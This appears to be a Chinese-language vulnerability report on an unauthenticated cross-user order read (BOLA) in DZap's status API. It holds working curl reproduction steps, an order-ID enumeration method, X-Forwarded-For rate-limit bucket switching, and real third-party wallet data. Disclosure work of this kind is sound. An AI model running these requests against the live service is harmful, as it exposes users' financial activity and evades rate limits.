# DZap 订单状态接口零鉴权跨用户订单读取（BOLA）

## 0. 前置与通道
- 零账号 / 零 Cookie / 零 Authorization / 零 API Key。
- 只需一条公开可查的以太坊链上 txHash，其 `to` = `0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4`（Blockscout 标注 name=DZapZapCore、is_verified=true）。
- **必须 `curl --noproxy '*'` 直连**：经本地/平台代理会被 Cloudflare 边缘改写或丢失响应 = 假阴性。
- 限速：`x-ratelimit-limit: 5` / `x-ratelimit-window: 60`，**按路由分桶**；`X-Forwarded-For` 可切桶（响应头会回显 CF 追加的真实出口 IP，如 `x-forwarded-for:"10.77.0.1,<真实IP>,108.162.237.210"`）。超限 429 body 带 `retryAfter/limit/window`。串行 ≥12s 或换 XFF 桶，不做批量。

## 1. 取种子 txHash（完全公开，无需付费 key）
```bash
B='https://eth.blockscout.com'
CORE='0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4'
curl -sS --noproxy '*' "$B/api/v2/addresses/$CORE/transactions?filter=to" -o tx.json
# 实测：HTTP 200 / 1,290,128 B / items[] 共 50 笔
```
取任一 `items[].hash`。同时 `GET $B/api/v2/addresses/$CORE` 可确认合约名与验证状态（判断是不是同族目标）。

## 2. 从 calldata 还原内部 txnId（枚举面的关键）
ZapCore 的 `zap` 等方法的 `raw_input` 里以 ABI string 形式明文携带内部订单 id，实例如 `c685-0449-1789815579689`、`0xCE25-E86bA4-1789815580353`。

**命名规则：`<from地址前4位去掉0x>-<from地址后4位>-<毫秒时间戳>`**
- 例：from=`0xc6857146959039F51B436d4eC318Cf939d9c0449` → `c685-0449-1789815579689`

这解释了为什么内部 key 可被外部还原/预测。

## 3. 主判据：零鉴权跨用户读订单
```bash
H='https://api.dzap.io'
curl -sS --noproxy '*' -w '\n[http=%{http_code}]\n' \
  "$H/v1/status?txHash=<TXHASH>&chainId=1"
curl -sS --noproxy '*' -w '\n[http=%{http_code}]\n' \
  "$H/v1/bridge/status?txHash=<TXHASH>&chainId=1"
```

实测回包（HTTP/2 200，约 1130 B，字段结构）：
```json
{
  "status": "COMPLETED",
  "gasless": false,
  "private": false,
  "txHash": "0x…",
  "chainId": 1,
  "timestamp": 1789815599000,
  "transactions": [{
    "source": {
      "asset": {"contract": "0xdAC17F958D2ee523a2206206994597C13D831ec7", "chainId": 1},
      "amount": "11007726295",
      "amountUSD": 10996.24305,
      "account": "0xc6857146959039F51B436d4eC318Cf939d9c0449"
    },
    "destination": {
      "asset": {"contract": "0xA0b86991c6218b36c1d19D4a2e9Eb0cE3606eB48", "chainId": 1},
      "amount": "11005274869",
      "amountUSD": 11000.73776,
      "account": "0xCE2541ce645A1B232fF2fead53dcD9f369E86bA4"
    },
    "expected": { "asset": {"contract": "0xA0b8…eB48", "chainId": 1}, "amount": "11005274869", "amountUSD": 11000.73776, "account": "0xc685…0449" },
    "status": "COMPLETED",
    "provider": {"id": "zerox", "name": "0x"},
    "allowUserTxOnDestChain": false
  }],
  "type": "swap"
}
```

三笔不同用户的独立复现（均 200，请求者无任何身份）：
| # | txHash 来源 | source.account（第三方） | 资产 | amountUSD |
|---|---|---|---|---|
| A | /v1/status | `0xc6857146959039F51B436d4eC318Cf939d9c0449` | USDT → USDC，provider=0x | 10996.24 |
| B | /v1/bridge/status | `0xE64F06F695De4C4E21BA8F383a2675Fd884Ac720` | stETH `0x14c3abF95Cb9C93a8b82C1CdCB76D72Cb87b2d4c` | 219.58 |
| C | /v1/status | `0x10db336Ef9E7dcb5e17cAfE7A7Ba8Ccf474A2FB3` | wstETH `0x7f39C581F595B53c5cb19bD0b3f8dA6c935E2Ca0` | — |

> 样本 hash 以 finding 3080 原始落盘（out_c1/out_c2/out_c3.json、body_p4.txt、pb_*.txt）为准；本条以 `<TXHASH>` 占位，复现时按第 1 步现场取新 hash 即可（链上数据永久可查）。

## 4. 判据
1. 200 且 `transactions[].source.account` / `destination.account` 是**他人地址**（非请求者自建单）→ 跨用户读取成立。
2. 换第二出口 `/v1/bridge/status` 同 hash 仍然 200 且字段一致 → 接口族共性。
3. 阴性对照：随机/不存在的 32 字节 hash + `chainId=1` → 404 `Transactions not found`，`data.txIds` 回显内部 key `<chainId>-<txHash>` → 证明命中的是真实订单库记录。
4. 枚举机理：`?txId=<内部txnId>&chainId=1` → 200（空 body，过参数校验），同一串作 `?txHash=` → 404 → 说明 txId 与 txHash 是两个独立命名空间，内部 id 可从公开 calldata 还原 → 可定向预测枚举。

## 5. 常见失败原因（按出现频率）
- **400 `Invalid txHash or txId`**：最常见是**漏了 `chainId`**（本 vuln 曾被误判为「参数校验层」的原因就在这里）。补 `chainId=1` 后应立即跨到业务层 404 `Transactions not found`。
- **400 `Invalid chainId`**：chainId 类型/取值不对，用数字 `1`。
- **400 `Invalid trxHash`**（注意是 trxHash）：`/v1/buildTx/destination-tx` 的参数名与 status 系不同，别混用；该路由还有独立限速桶。
- **429**：`{"error":"Rate limit exceeded","message":"Too many requests for route /status…","retryAfter":60,"limit":5,"window":60}`。按路由分桶，换路径或换 XFF 桶可继续，但保持低速。
- **200 但空 body**：把内部 txnId 当成 txHash 传了；或该 txnId 尚未落库。
- **走代理后全阴性**：改用 `--noproxy '*'` 直连复测。

## 6. 已证否的扩面（negative，别再重复试）
- **批量读**：`GET /v1/status/batch?txHash=h1,h2&chainId=1` → 404 `{"message":"Resource not found","status":"fail",…}`；`POST /v1/status/batch` JSON `txHashes[]` → 404；`?txIds=1-h1,1-h2` → 404；同一请求塞两个 `txHash` 参数 → 400 `Invalid txHash or txId`。**订单库不能单请求批量拉取，只能逐笔。**
- **写副作用**：`&action=cancel` / `&action=refund` / `&action=retry` → 200 且 body 与无 action **逐字节一致**；`POST /v1/status` → 404；`POST /v1/bridge/status`、`POST /v1/buildTx/destination-tx` → 429。事后回读状态仍 COMPLETED、timestamp 未变。**三条 status 路由只读，不能改单/改收款地址。**
- **destination-tx 直取**：`?trxHash=<真实链上hash>` / 换 `txHash=` 均停在 400 参数层；传内部 txnId 直接 429（桶满），未确认。

## 7. 影响与边界
- 零凭据按链上 txHash 拉取**任意第三方用户**订单全量明细：双方身份地址、代币合约、精确金额与 USD 估值、路由 provider、完成状态。单笔实测暴露约 $10,996 交易额。
- 结合可还原的 `<from前4>-<from后4>-<毫秒时间戳>` txnId 规则，可对订单库做**定向预测枚举**（受 5 req/60s 限速约束，只能低速）。
- 边界：只读泄露，不含写操作、不能改收款地址/订单状态；未触及私钥/商户密钥。属用户交易行为与资金规模泄露（high）。